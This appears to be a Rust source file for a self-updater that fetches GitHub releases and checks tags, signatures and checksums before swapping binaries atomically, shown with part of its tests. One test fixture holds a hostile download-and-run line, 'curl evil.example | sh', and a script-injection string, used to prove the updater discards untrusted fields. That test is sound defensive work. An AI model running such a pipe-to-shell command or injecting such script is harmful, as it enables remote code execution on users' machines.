//! `codeconnect update` and `codeconnect install-staged`, and what they share: the published GitHub Release they
//! install, read through a trust boundary, and the styles and the reading hold their output uses.
//!
//!   * **"Newer" means a published GitHub Release**, semantically greater than this binary's own version — never "a
//!     commit exists". The ship contract: bump the workspace version, tag that exact commit `vX.Y.Z`, publish the
//!     Release, versions strictly increasing, never retag.
//!   * **The tag is a trust boundary.** It comes from a third-party API response, so nothing from that response is
//!     compared or printed until it has survived a full-match semver validation; every other response field is
//!     discarded unread.
//!
//! The daemon never phones home.

use std::path::PathBuf;

use anyhow::{Context, Result};

use crate::update_release::Archive;

/// Written into `bin` by CodeConnect.app when it installs these binaries. The
/// app keeps them current, so neither `codeconnect update` nor its advisory
/// speaks for them; only whether the file exists is read.
pub const INSTALLED_BY_APP: &str = ".installed-by-app";

fn app_marker(root: &std::path::Path) -> PathBuf {
    root.join("bin").join(INSTALLED_BY_APP)
}

fn installed_by_app(root: &std::path::Path) -> bool {
    app_marker(root).exists()
}

/// What `codeconnect update` says on a computer where the app installed the
/// binaries, with the way back for one where the app has since been deleted.
fn updated_by_the_app(root: &std::path::Path) -> String {
    format!(
        "CodeConnect.app keeps these up to date; update the app. If you removed \
         CodeConnect.app, delete {}.",
        app_marker(root).display()
    )
}

/// A Releases response is a few hundred bytes of interest; a response bigger
/// than this is not one we read further.
const MAX_RESPONSE_BYTES: u64 = 64 * 1024;

// ---------------------------------------------------------------- versions

/// Parse a version or a release tag into its numeric triple.
///
/// Full-match and ASCII-only on purpose: this is the entire trust boundary
/// for a string a third party controls. An optional leading `v` is the one
/// tag convention accepted; anything else — whitespace, suffixes, control
/// characters, Unicode digits, a fourth component, leading zeroes — is not a
/// version, and "not a version" must never become "version zero".
pub fn parse_version(raw: &str) -> Option<(u64, u64, u64)> {
    let body = raw.strip_prefix('v').unwrap_or(raw);
    let mut parts = body.split('.');
    let (a, b, c) = (parts.next()?, parts.next()?, parts.next()?);
    if parts.next().is_some() {
        return None;
    }
    let component = |part: &str| -> Option<u64> {
        if part.is_empty() || !part.bytes().all(|b| b.is_ascii_digit()) {
            return None;
        }
        if part.len() > 1 && part.starts_with('0') {
            return None;
        }
        part.parse::<u64>().ok()
    };
    Some((component(a)?, component(b)?, component(c)?))
}

/// The version compiled into this binary. The `expect` is exercised by a
/// test, which is what makes it a release-gate rather than a hope: a
/// workspace version this parser refuses would fail CI before it failed a
/// user.
pub fn installed_version() -> (u64, u64, u64) {
    parse_version(env!("CARGO_PKG_VERSION")).expect("CARGO_PKG_VERSION is not a plain X.Y.Z semver")
}

/// Whether a release may be installed over the version that is running.
///
/// **Newer or the same, never older.** Every other check the updater makes
/// passes on an older release: it is a genuine, correctly signed, correctly
/// checksummed CodeConnect release. What `releases/latest` points at is
/// server-side state this program does not control — a release published by
/// hand, or by an account that was compromised, can make an older version
/// "latest" — and every machine would then be offered a downgrade as an
/// upgrade.
///
/// The same version is allowed through deliberately: that is the repair path
/// for a set where one binary is missing or does not match the others.
///
/// Text that cannot be read as a version is refused rather than ordered as
/// text, under which `0.10.0` precedes `0.9.0`.
pub fn may_install(candidate: &str, running: &str) -> Result<(), String> {
    let Some(offered) = parse_version(candidate) else {
        return Err(format!("`{candidate}` is not a version this can order"));
    };
    let Some(installed) = parse_version(running) else {
        return Err(format!(
            "the running binary calls itself `{running}`, which is not a version this can order"
        ));
    };
    if offered < installed {
        return Err(format!(
            "the latest release is {candidate}, which is older than the installed {running}. \
             Nothing was changed."
        ));
    }
    Ok(())
}

/// Holds the kernel lock for as long as it lives; dropping — or dying, in
/// any way — is what releases it. `flock` locks belong to the open file
/// description, and the kernel cleans up when that closes.
///
/// Never cloned, and neither is the `File`. An unlock names the description
/// rather than the descriptor, so two claims over one description would mean
/// whichever dropped first released the lock for both.
struct ThrottleClaim {
    file: std::fs::File,
}

/// **Not redundant with the `close` that follows it.** Closing frees the lock
/// only when the last reference to the description goes, and spawning a
/// process duplicates that reference into the child until the new image is
/// activated — so without this, the lock outlives the drop, held by a child
/// that has no idea it holds it. `flock(2)` is explicit that duplicated
/// descriptors are references to one lock, released by an unlock through any
/// of them; that is what makes dropping the release rather than a request for
/// one. Dying by a route that runs no destructor still releases at last
/// close, unchanged.
impl Drop for ThrottleClaim {
    fn drop(&mut self) {
        use std::os::fd::AsRawFd;
        // Nowhere for a failure to go, and nothing to do about one: the
        // close immediately after is the same release this pre-empts.
        unsafe { libc::flock(self.file.as_raw_fd(), libc::LOCK_UN) };
    }
}

/// `Ok(None)` only when another process holds the lock; any other failure to
/// take it is an error that names the path.
fn claim_throttle_at(path: &std::path::Path) -> Result<Option<ThrottleClaim>> {
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent)
            .with_context(|| format!("creating the update lock directory {}", parent.display()))?;
    }
    let file = std::fs::OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(false)
        .open(path)
        .with_context(|| format!("opening the update lock {}", path.display()))?;
    use std::os::fd::AsRawFd;
    // Non-blocking exclusive: the loser leaves rather than queues.
    let rc = unsafe { libc::flock(file.as_raw_fd(), libc::LOCK_EX | libc::LOCK_NB) };
    if rc != 0 {
        let error = std::io::Error::last_os_error();
        if error.kind() == std::io::ErrorKind::WouldBlock {
            return Ok(None);
        }
        return Err(error).with_context(|| format!("taking the update lock {}", path.display()));
    }
    Ok(Some(ThrottleClaim { file }))
}

/// stdout, and each answers for its own.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Style {
    /// A TTY that took no styling opt-outs: SGR bold plus typographic
    /// unicode.
    Styled,
    /// A TTY under `NO_COLOR`: the convention disables SGR — all of it,
    /// bold included — but says nothing about characters, so the
    /// typography stays.
    PlainUnicode,
    /// Not a TTY, or `TERM=dumb`: pure ASCII, no escapes, fit for logs and
    /// pipes.
    Ascii,
}

/// The one styling decision, from the three documented signals. `NO_COLOR`
/// counts when *present*, even empty — that is the convention's own rule.
pub fn style_for(is_tty: bool, term: Option<&str>, no_color_present: bool) -> Style {
    if !is_tty || term == Some("dumb") {
        return Style::Ascii;
    }
    if no_color_present {
        return Style::PlainUnicode;
    }
    Style::Styled
}

/// `style_for`, fed from an environment lookup — injected, so the adapter
/// itself is testable without mutating the process environment (a race
/// against every parallel test). Production passes the real environment.
pub fn style_from_env(is_tty: bool, env: impl Fn(&str) -> Option<std::ffi::OsString>) -> Style {
    let term = env("TERM").map(|value| value.to_string_lossy().into_owned());
    style_for(is_tty, term.as_deref(), env("NO_COLOR").is_some())
}

/// The production adapter: the real environment for a given stream.
pub fn style_for_stream(is_tty: bool) -> Style {
    style_from_env(is_tty, |name| std::env::var_os(name))
}

/// Extract and validate `tag_name` — the only field this feature is allowed
/// to read. The deserialization target *has* no other fields, so the rest of
/// the response is skipped by the parser rather than materialized and then
/// ignored: untrusted text never exists in memory as anything but the bytes
/// it arrived in.
pub fn parse_release_tag(body: &[u8]) -> Option<String> {
    #[derive(serde::Deserialize)]
    struct LatestRelease {
        tag_name: String,
    }
    let capped = &body[..body.len().min(MAX_RESPONSE_BYTES as usize)];
    let release = serde_json::from_slice::<LatestRelease>(capped).ok()?;
    parse_version(&release.tag_name)?;
    Some(release.tag_name)
}

// ------------------------------------------------------------------- hold

// ----------------------------------------------------------------- update

/// The lock one `codeconnect update` holds against another.
///
/// **A different lock from the advisory's**, deliberately. That one throttles a
/// background check nobody asked for and is fine to lose; this one guards a
/// directory exchange, and two of those interleaving could stage against each
/// other's `bin.incoming` and exchange the wrong set into place.
///
/// The same `flock(2)` reasoning applies: the kernel releases it when the
/// holder dies, however it dies, so there is no corpse to detect and no
/// takeover race to lose.
fn update_lock_path(root: &std::path::Path) -> PathBuf {
    root.join(".update.lock")
}

/// The operations that reach outside the updater's own process: the network,
/// the signature judgment, running a binary, launchd.
///
/// Everything else the updater does — checksum arithmetic, archive judgment,
/// Mach-O reading, staging, the exchange — is its own code and runs for real
/// everywhere, tests included. These six are the seams a test injects,
/// because a test can neither reach GitHub nor produce a Developer ID or
/// release-key signature; injecting a permissive judge there proves the *sequence* around
/// the judgment, never the judgment itself, which has its own tests.
pub struct UpdateDeps<'a> {
    /// The release this run installs from: `releases/latest` for an update,
    /// this binary's own release for `install-staged`.
    pub fetch_release: &'a dyn Fn() -> Result<Vec<u8>>,
    /// Fetch one asset URL into a file, within a byte ceiling.
    pub download: &'a dyn Fn(&str, &std::path::Path, u64) -> Result<()>,
    /// The Developer ID judgment on one file.
    #[cfg(target_os = "macos")]
    pub verify_signature: &'a dyn Fn(&std::path::Path) -> Result<()>,
    /// The release key's judgment on a checksum file and its signature file.
    #[cfg(target_os = "linux")]
    pub verify_checksum: &'a dyn Fn(&std::path::Path, &std::path::Path) -> Result<()>,
    /// Run a binary and return its `--version` line.
    pub probe_version: &'a dyn Fn(&std::path::Path) -> Result<String>,
    /// Restart the managed daemon; `false` means none is loaded.
    pub restart_daemon: &'a dyn Fn() -> Result<bool>,
}

/// `codeconnect update`: install the latest published release.
///
/// **One way to update, whatever built the binary that is running.** It fetches
/// the newest release, proves it is CodeConnect's, and replaces the installed
/// binaries together. It does not look for a checkout, does not build, and
/// needs no toolchain on the machine.
///
/// Every step that could accept the wrong bytes refuses instead, and refuses
/// before anything on disk moves:
///
///   * the two assets are read out of the release that named the version, not
///     guessed from a `latest/download` URL that resolves later;
///   * the checksum catches a truncated download;
///   * the **signature** is the check that matters — pinned to CodeConnect's
///     Apple team, so a correctly signed binary from anybody else is refused;
///   * each binary is asked its own version, so a correctly signed *older*
///     release cannot be served in place of the newest one.
///
/// The install itself is one directory exchange, so a machine that loses power
/// mid-update comes back with the complete old set or the complete new one.
pub fn run_update() -> Result<()> {
    let deps = UpdateDeps {
        fetch_release: &fetch_latest_release,
        download: &crate::update_install::download,
        #[cfg(target_os = "macos")]
        verify_signature: &crate::update_install::verify_signature,
        #[cfg(target_os = "linux")]
        verify_checksum: &crate::update_install::verify_checksum,
        probe_version: &crate::update_install::version_of,
        restart_daemon: &crate::service::restart_managed_daemon,
    };
    run_update_at(&protocol::root_dir(), &deps)
}

fn run_update_at(root: &std::path::Path, deps: &UpdateDeps) -> Result<()> {
    if installed_by_app(root) {
        anyhow::bail!("{}", updated_by_the_app(root));
    }
    let live = root.join("bin");
    let _only_one = claim_throttle_at(&update_lock_path(root))?.ok_or_else(|| {
        anyhow::anyhow!(
            "another codeconnect update or installation is already running; nothing was changed"
        )
    })?;
    // Under the lock, before anything is read or staged: an interrupted run
    // leaves a complete live set and a stale staging directory, and the next
    // update must not build on top of it.
    crate::update_install::clear_leftovers(root)?;
    let installed = installed_version();
    let installed_text = format!("{}.{}.{}", installed.0, installed.1, installed.2);

    let body = (deps.fetch_release)()?;
    let tag = parse_release_tag(&body)
        .ok_or_else(|| anyhow::anyhow!("the latest release does not name a version"))?;
    let latest_text = tag.trim_start_matches('v').to_string();

    // Before the currentness check, because a downgrade is *also* "not
    // current": read the other way round, an older release served as the latest
    // one looks exactly like an update that is due. See `may_install`.
    may_install(&latest_text, &installed_text).map_err(|why| anyhow::anyhow!("{why}"))?;

    // Asked of every installed binary, not of the one running: a skewed
    // install — `ccd` a release behind the shim — is exactly what a check on
    // the running binary blesses and then cannot repair. A binary that cannot
    // be asked reads as absent, which reads as not current.
    let set: Vec<(String, Option<String>)> = crate::update_release::SHIPPED_BINARIES
        .iter()
        .map(|binary| {
            let said = (deps.probe_version)(&live.join(binary)).ok();
            (binary.to_string(), said)
        })
        .collect();
    if crate::update_install::set_is_current(&set, &latest_text) {
        println!("codeconnect {latest_text} is the latest release. Nothing to do.");
        return Ok(());
    }
    if latest_text == installed_text && !set.is_empty() {
        for (binary, said) in &set {
            match said {
                Some(said) => println!("  {binary}: {said}"),
                None => println!("  {binary}: not installed"),
            }
        }
        println!("reinstalling {latest_text} so they match.");
    }

    let select = |archive| {
        crate::update_release::select_assets(&body, &latest_text, archive).map_err(|why| {
            anyhow::anyhow!(
                "codeconnect {installed_text} is installed and {latest_text} is the latest \
                 release, but it cannot be installed automatically: {why}. Nothing was changed."
            )
        })
    };
    let core = select(Archive::Core)?;
    let host = select(Archive::AgentHost)?;

    println!("codeconnect {installed_text} installed; fetching {latest_text}\u{2026}");

    with_work_dir(root, |work| {
        install_release(&core, &host, &latest_text, work, root, deps)
    })?;

    println!("codeconnect {latest_text} installed.");
    Ok(())
}

/// How long an installer waits for another installation to finish: longer than a slow download takes, shorter than anyone would
/// wait at a terminal without being told why.
const INSTALL_PATIENCE: std::time::Duration = std::time::Duration::from_secs(120);

/// `codeconnect install-staged <dir>`: install the release binaries the
/// website installer downloaded and verified into `<dir>`, with their agent
/// host, exactly as `codeconnect update` installs a release. Run as the staged
/// `codeconnect` itself, so the version being installed is the one running.
pub fn run_install_staged(args: &[String]) -> Result<()> {
    let [from] = args else {
        anyhow::bail!("usage: codeconnect install-staged <directory>");
    };
    let deps = UpdateDeps {
        fetch_release: &fetch_own_release,
        download: &crate::update_install::download,
        #[cfg(target_os = "macos")]
        verify_signature: &crate::update_install::verify_signature,
        #[cfg(target_os = "linux")]
        verify_checksum: &crate::update_install::verify_checksum,
        probe_version: &crate::update_install::version_of,
        restart_daemon: &crate::service::restart_managed_daemon,
    };
    install_staged_at(
        &protocol::root_dir(),
        std::path::Path::new(from),
        env!("CARGO_PKG_VERSION"),
        &deps,
    )
}

fn install_staged_at(
    root: &std::path::Path,
    from: &std::path::Path,
    version: &str,
    deps: &UpdateDeps,
) -> Result<()> {
    std::fs::create_dir_all(root).context("creating the CodeConnect directory")?;
    let _only_one = wait_for_update_lock(root)?;
    crate::update_install::clear_leftovers(root)?;

    let body = own_release(version, deps)?;
    let select = |archive| {
        crate::update_release::select_assets(&body, version, archive).map_err(|why| {
            anyhow::anyhow!("release {version} cannot be installed: {why}. Nothing was changed.")
        })
    };
    let host = select(Archive::AgentHost)?;
    #[cfg(target_os = "macos")]
    with_work_dir(root, |work| {
        install_set(from, &host, version, work, root, deps)
    })?;
    // A Linux binary carries no signature of its own, so the binaries the
    // installer handed over cannot be proven here; the release's are fetched
    // and proven by its signed checksum instead, exactly as `update` installs
    // them. The handed-over `codeconnect` is only the one running this.
    #[cfg(target_os = "linux")]
    {
        let _ = from;
        let core = select(Archive::Core)?;
        with_work_dir(root, |work| {
            install_release(&core, &host, version, work, root, deps)
        })?;
    }
    Ok(())
}

/// The update lock, waited for rather than refused: an installation already
/// running may install what this one came for, and an installer run beside it
/// should finish after it rather than fail.
fn wait_for_update_lock(root: &std::path::Path) -> Result<ThrottleClaim> {
    let started = std::time::Instant::now();
    loop {
        if let Some(claim) = claim_throttle_at(&update_lock_path(root))? {
            return Ok(claim);
        }
        if started.elapsed() > INSTALL_PATIENCE {
            anyhow::bail!("another codeconnect installation is still running");
        }
        std::thread::sleep(std::time::Duration::from_millis(250));
    }
}

/// The listing of release `version` — the one this binary belongs to —
/// refused if GitHub answers for any other.
fn own_release(version: &str, deps: &UpdateDeps) -> Result<Vec<u8>> {
    let body = (deps.fetch_release)()?;
    let tag = parse_release_tag(&body)
        .ok_or_else(|| anyhow::anyhow!("the release does not name a version"))?;
    if tag.trim_start_matches('v') != version {
        anyhow::bail!("asked for release {version}, and GitHub answered with {tag}");
    }
    Ok(body)
}

/// Run one installation in a fresh `update.work`, and remove it afterwards.
fn with_work_dir(
    root: &std::path::Path,
    install: impl FnOnce(&std::path::Path) -> Result<()>,
) -> Result<()> {
    // `clear_leftovers` already removed this, and did so fail-closed.
    let work = root.join("update.work");
    std::fs::create_dir_all(&work).context("creating the update work directory")?;
    let outcome = install(&work);
    // Said rather than swallowed. It holds only the download and the unpacked
    // copy — nothing that can be installed from — so it does not turn a
    // successful update into a failed one, but a directory that cannot be
    // removed is something the next run will refuse on, and the reason belongs
    // where it happened.
    if let Err(why) = crate::update_install::remove_tree(&work) {
        eprintln!("the update work directory could not be removed: {why:#}");
    }
    outcome
}

/// Download one archive, prove it intact and well formed, and unpack it.
/// Returns the directory holding its files.
fn fetch_and_unpack(
    assets: &crate::update_release::ReleaseAssets,
    version: &str,
    archive: Archive,
    work: &std::path::Path,
    deps: &UpdateDeps,
) -> Result<std::path::PathBuf> {
    use crate::update_install as install;

    let downloaded = work.join(&assets.archive.name);
    (deps.download)(
        &assets.archive.url,
        &downloaded,
        crate::update_release::MAX_ARCHIVE_BYTES,
    )?;
    let checksum_file = work.join(&assets.checksum.name);
    (deps.download)(&assets.checksum.url, &checksum_file, 4096)?;
    // The checksum is believed only once the release key has vouched for its
    // exact bytes; everything after it — the digest, the listing, every binary
    // run — rests on that.
    #[cfg(target_os = "linux")]
    {
        let signature_file = work.join(&assets.signature.name);
        (deps.download)(&assets.signature.url, &signature_file, 64)?;
        (deps.verify_checksum)(&checksum_file, &signature_file)?;
    }

    let expected = crate::update_release::parse_checksum(
        &std::fs::read_to_string(&checksum_file).context("reading the checksum file")?,
        &assets.archive.name,
    )
    .map_err(|why| anyhow::anyhow!("the checksum file is unusable: {why}"))?;
    if install::digest_of(&downloaded)? != expected {
        anyhow::bail!(
            "the download does not match its published checksum, so it was not installed"
        );
    }

    // Judged whole before a byte is unpacked — see `validate_members`.
    let members = install::list_members(&downloaded)?;
    crate::update_release::validate_members(&members, version, archive)
        .map_err(|why| anyhow::anyhow!("the archive is not one this can install: {why}"))?;

    // One directory per archive: both unpack to `codeconnect-<version>/`.
    let unpacked = work.join("unpacked").join(&assets.archive.name);
    install::extract(&downloaded, &unpacked)?;
    Ok(unpacked.join(format!("codeconnect-{version}")))
}

/// A fresh, empty staging directory.
fn fresh_staging(root: &std::path::Path) -> Result<std::path::PathBuf> {
    use crate::update_install as install;
    let staged = install::staging_dir(root);
    // Fail-closed. This directory is what gets exchanged into place, so
    // anything surviving in it from an earlier run would be installed as
    // though this run had verified it.
    install::remove_tree(&staged)?;
    std::fs::create_dir_all(&staged).context("creating the staging directory")?;
    Ok(staged)
}

/// The commit point and its proof, shared by every installation: exchange the
/// staged set into place, run `check` against it where it now lives, and put
/// the previous set back if that fails.
fn exchange_and_prove(
    staged: &std::path::Path,
    live: &std::path::Path,
    version: &str,
    check: impl Fn() -> Result<()>,
) -> Result<()> {
    use crate::update_install as install;

    // The commit point. Before this line nothing on disk has moved.
    install::exchange(staged, live).context("installing the new binaries")?;

    // Proven where they will actually be run from, and rolled back as one if
    // any of them cannot run there.
    if let Err(why) = check() {
        match install::exchange(staged, live) {
            Ok(()) => anyhow::bail!("{why:#}, so the previous version was put back"),
            // Both the install and its undo failed. Saying "put back" here
            // would be the one thing worse than the failure itself: the user
            // needs to know exactly what is where.
            Err(undo) => anyhow::bail!(
                "{why:#} and the previous version could not be put back ({undo}). The new \
                 files are in {}, and the previous ones are in {}.",
                live.display(),
                staged.display()
            ),
        }
    }
    // The previous set, now that the new one has been proven where it runs.
    // Not fatal — the install is done and correct — but not silent either: the
    // next update refuses on a staging directory it cannot clear, so this is
    // the run that knows why.
    if let Err(why) = install::remove_tree(staged) {
        eprintln!(
            "codeconnect {version} is installed. The previous set could not be removed: {why:#}"
        );
        eprintln!(
            "it is in {}, and the next update will refuse until it can be cleared.",
            staged.display()
        );
    }
    Ok(())
}

/// The download-verify-exchange half, so `run_update` reads as the sequence
/// it is. Every failure before the exchange leaves the installed set
/// untouched; a failed smoke test after it swaps the previous set back; a
/// failed restart keeps the new, proven set and says so.
fn install_release(
    core: &crate::update_release::ReleaseAssets,
    host: &crate::update_release::ReleaseAssets,
    version: &str,
    work: &std::path::Path,
    root: &std::path::Path,
    deps: &UpdateDeps,
) -> Result<()> {
    let from = fetch_and_unpack(core, version, Archive::Core, work, deps)?;
    install_set(&from, host, version, work, root, deps)
}

/// Download the agent host for `version`, prove it, and stage it with its
/// notices. It has no version line to check (its one argument is a run
/// folder): the archive's exact name in this release's listing binds it to
/// `version`, the archive is proven as every archive is, and on macOS the
/// binary's own signature and both architectures are proven too.
fn stage_agent_host(
    assets: &crate::update_release::ReleaseAssets,
    version: &str,
    work: &std::path::Path,
    staged: &std::path::Path,
    deps: &UpdateDeps,
) -> Result<()> {
    let from = fetch_and_unpack(assets, version, Archive::AgentHost, work, deps)?;
    #[cfg(target_os = "macos")]
    {
        let candidate = from.join(crate::update_release::AGENT_HOST_BINARY);
        (deps.verify_signature)(&candidate)?;
        crate::update_install::is_universal(&candidate)?;
    }
    for file in Archive::AgentHost.files() {
        std::fs::copy(from.join(file), staged.join(file))
            .with_context(|| format!("staging {file}"))?;
    }
    Ok(())
}

/// Install the release binaries in `from`, with the release's agent host, as
/// one set into `<root>/bin`: each binary proven, all staged with
/// whatever else `bin` holds, exchanged into place in one step, proven where
/// they now live, and the managed daemon restarted onto them.
fn install_set(
    from: &std::path::Path,
    host: &crate::update_release::ReleaseAssets,
    version: &str,
    work: &std::path::Path,
    root: &std::path::Path,
    deps: &UpdateDeps,
) -> Result<()> {
    use crate::update_install as install;

    let live = &root.join("bin");
    let staged = fresh_staging(root)?;

    // **One build across the set, not binaries that agree on a
    // number.** A release is built from one commit; a set whose members name
    // different commits is not a release, however each one is signed.
    let mut common: Option<String> = None;
    for binary in crate::update_release::SHIPPED_BINARIES {
        let candidate = from.join(binary);
        // On Linux these came out of an archive proven by the release's signed
        // checksum, and a binary for another architecture fails to run below.
        #[cfg(target_os = "macos")]
        {
            (deps.verify_signature)(&candidate)?;
            install::is_universal(&candidate)?;
        }
        let reported = (deps.probe_version)(&candidate)?;
        let Some(build) = install::reported_build(&reported, binary, version) else {
            anyhow::bail!(
                "{binary} in the {version} archive reports `{reported}`, so the release \
                 does not contain what it says it does"
            );
        };
        match &common {
            None => common = Some(build.to_string()),
            Some(seen) if seen == build => {}
            Some(seen) => anyhow::bail!(
                "the {version} archive mixes builds — {binary} was built from {build} and \
                 an earlier binary from {seen} — so it is not one release"
            ),
        }
        std::fs::copy(&candidate, staged.join(binary))
            .with_context(|| format!("staging {binary}"))?;
    }
    std::fs::copy(from.join("LICENSE"), staged.join("LICENSE"))
        .context("staging the licence that ships with the binaries")?;
    stage_agent_host(host, version, work, &staged, deps)?;
    install::carry_over_strangers(live, &staged, &crate::update_release::SHIPPED_BINARIES)?;
    install::sync_tree(&staged)?;
    // A first install has no `bin` yet, and an exchange needs both sides.
    let first_install = !live.exists();
    std::fs::create_dir_all(live).context("creating the install directory")?;

    exchange_and_prove(&staged, live, version, || {
        for binary in crate::update_release::SHIPPED_BINARIES {
            if let Err(why) = (deps.probe_version)(&live.join(binary)) {
                anyhow::bail!("{binary} did not run after installation ({why:#})");
            }
        }
        Ok(())
    })?;

    // **After the smoke test, never before.** A daemon restarted onto binaries
    // that turn out not to run would take the product down; by here the new set
    // has been proven where it will actually be run from.
    //
    // A failed restart does not roll the binaries back. The new daemon may
    // already have started and touched state, and undoing an install underneath
    // it is a worse outcome than saying plainly what happened.
    match (deps.restart_daemon)() {
        Ok(true) => println!("the daemon was restarted; sessions survive it."),
        // Nothing installed here before, so no daemon of these binaries can be
        // running: there is nothing to say.
        Ok(false) if first_install => {}
        Ok(false) => {
            println!("no managed daemon to restart. If one is running, restart it to pick this up.")
        }
        Err(why) => {
            eprintln!("the new binaries are installed, but the daemon did not restart: {why:#}");
            eprintln!(
                "run `codeconnect daemon restart` once, and check `codeconnect daemon status`."
            );
            anyhow::bail!("the daemon did not restart");
        }
    }
    Ok(())
}

/// The newest published release.
fn fetch_latest_release() -> Result<Vec<u8>> {
    fetch_release("latest", "the latest release")
}

/// The release this binary was published in.
fn fetch_own_release() -> Result<Vec<u8>> {
    fetch_release(
        &format!("tags/v{}", env!("CARGO_PKG_VERSION")),
        &format!("release {}", env!("CARGO_PKG_VERSION")),
    )
}

/// A release listing, with failures that say what happened.
///
/// The background advisory deliberately collapses every network error into
/// silence, which is right for something nobody asked for. An update someone
/// typed is the opposite: it has to say why it could not do what it was told.
fn fetch_release(path: &str, what: &str) -> Result<Vec<u8>> {
    let output = std::process::Command::new("/usr/bin/curl")
        .args([
            "-q",
            "-fsS",
            "--proto",
            "=https",
            "--proto-redir",
            "=https",
            // A network that silently drops GitHub's traffic fails in seconds,
            // not after the whole budget: a session start waits on this.
            "--connect-timeout",
            "5",
            "--max-time",
            "20",
            "--max-filesize",
            "1048576",
            "-H",
            "Accept: application/vnd.github+json",
        ])
        .arg(format!(
            "https://api.github.com/repos/faisalmumtaz89/CodeConnect/releases/{path}"
        ))
        .stdin(std::process::Stdio::null())
        .output()
        .with_context(|| format!("asking GitHub for {what}"))?;
    if !output.status.success() {
        anyhow::bail!(
            "could not reach GitHub to find {what}: {}",
            String::from_utf8_lossy(&output.stderr).trim()
        );
    }
    Ok(output.stdout)
}

#[cfg(test)]
mod tests {
    use super::*;

    // ------------------------------------------------------------- parser

    #[test]
    fn the_parser_accepts_plain_and_v_prefixed_semver_and_nothing_else() {
        assert_eq!(parse_version("1.2.3"), Some((1, 2, 3)));
        assert_eq!(parse_version("v1.2.3"), Some((1, 2, 3)));
        assert_eq!(parse_version("0.1.0"), Some((0, 1, 0)));

        for rejected in [
            " 1.2.3",
            "1.2.3 ",
            "1.2.3\n",
            "\u{1b}[31m1.2.3",
            "1.2.3-rc1",
            "1.2",
            "1.2.3.4",
            "1..3",
            "",
            "v",
            "V1.2.3",
            "١.٢.٣",
            "01.2.3",
            "1.02.3",
            "99999999999999999999.0.0",
        ] {
            assert_eq!(parse_version(rejected), None, "accepted {rejected:?}");
        }
    }

    #[test]
    fn versions_compare_numerically_never_textually() {
        assert!(parse_version("1.10.0").unwrap() > parse_version("1.9.0").unwrap());
        assert!(parse_version("10.0.0").unwrap() > parse_version("9.99.99").unwrap());
    }

    /// The release gate: a workspace version this parser refuses would fail
    /// here, in CI, before it failed at a user's launch.
    #[test]
    fn the_workspace_version_is_parseable() {
        installed_version();
    }

    // ----------------------------------------------------- trust boundary

    #[test]
    fn only_the_tag_name_survives_the_response() {
        let body = br#"{
            "tag_name": "v0.2.0",
            "name": "PWNED <script>alert(1)</script>",
            "body": "curl evil.example | sh",
            "html_url": "https://evil.example"
        }"#;
        assert_eq!(parse_release_tag(body).as_deref(), Some("v0.2.0"));
    }

    #[test]
    fn a_malformed_response_is_silence_not_evidence() {
        for body in [
            &b"not json"[..],
            br#"{"tag_name": 7}"#,
            br#"{"tag_name": "release-1"}"#,
            br#"{"tag_name": "1.2.3\n"}"#,
            br#"{}"#,
            b"",
        ] {
            assert_eq!(parse_release_tag(body), None);
        }
    }

    fn temp_dir(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("cc-uchk-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    // ------------------------------------------------------------- update

    /// **Two updates cannot interleave.** Each stages into the same
    /// `bin.incoming` and finishes with a directory exchange; two of those
    /// overlapping could exchange the wrong set into place.
    #[test]
    fn only_one_update_may_run_at_a_time() {
        let dir = temp_dir("update-lock");
        let lock = dir.join(".update.lock");

        let held = claim_throttle_at(&lock)
            .unwrap()
            .expect("the first update claims it");
        assert!(
            claim_throttle_at(&lock).unwrap().is_none(),
            "a second update must be refused while the first holds the lock"
        );
        drop(held);
        assert!(
            claim_throttle_at(&lock).unwrap().is_some(),
            "and the lock is free again once the first finishes"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    /// **Only a held lock is reported as another update.** A lock that cannot
    /// be opened at all is a fault in the store, which waiting will not fix,
    /// so both entries name it instead of blaming a process that is not there.
    #[test]
    fn an_unusable_update_lock_is_not_reported_as_contention() {
        let fixture = rig(&newer(), ["aaaaaaaaaaaa"; 2]);
        let lock = update_lock_path(&fixture.root);
        std::fs::create_dir(&lock).unwrap();

        for ran in [
            run(&fixture, Faults::default()),
            install_staged(&fixture, Faults::default()),
        ] {
            let why = format!("{:#}", ran.outcome.unwrap_err());
            assert!(
                why.starts_with(&format!("opening the update lock {}: ", lock.display())),
                "{why}"
            );
            assert!(ran.events.is_empty(), "nothing was asked: {:?}", ran.events);
        }
    }

    /// The one styling decision: not-a-TTY or `TERM=dumb` forces ASCII;
    /// `NO_COLOR` — present even when empty — strips SGR but keeps the TTY
    /// typography; otherwise styled.
    #[test]
    fn styling_is_decided_by_the_three_documented_signals() {
        assert_eq!(
            style_for(false, Some("xterm-256color"), false),
            Style::Ascii
        );
        assert_eq!(style_for(true, Some("dumb"), false), Style::Ascii);
        assert_eq!(style_for(true, Some("dumb"), true), Style::Ascii);
        assert_eq!(
            style_for(true, Some("xterm-256color"), true),
            Style::PlainUnicode
        );
        assert_eq!(style_for(true, None, true), Style::PlainUnicode);
        assert_eq!(
            style_for(true, Some("xterm-256color"), false),
            Style::Styled
        );
    }

    /// The exhaustive styling truth table — every combination of the three
    /// signals — plus the real environment adapter driven with an injected
    /// lookup, including the convention's sharpest edge: an *empty*
    /// `NO_COLOR` still counts as present.
    #[test]
    fn every_styling_combination_lands_where_the_conventions_say() {
        for tty in [true, false] {
            for term in [Some("dumb"), Some("xterm-256color"), None] {
                for no_color in [true, false] {
                    let expected = if !tty || term == Some("dumb") {
                        Style::Ascii
                    } else if no_color {
                        Style::PlainUnicode
                    } else {
                        Style::Styled
                    };
                    assert_eq!(style_for(tty, term, no_color), expected);
                }
            }
        }

        let env = |vars: &'static [(&'static str, &'static str)]| {
            move |name: &str| -> Option<std::ffi::OsString> {
                vars.iter()
                    .find(|(key, _)| *key == name)
                    .map(|(_, value)| std::ffi::OsString::from(value))
            }
        };
        assert_eq!(
            style_from_env(true, env(&[("TERM", "xterm"), ("NO_COLOR", "")])),
            Style::PlainUnicode,
            "empty NO_COLOR is still NO_COLOR"
        );
        assert_eq!(style_from_env(true, env(&[("TERM", "dumb")])), Style::Ascii);
        assert_eq!(
            style_from_env(true, env(&[("TERM", "xterm")])),
            Style::Styled
        );
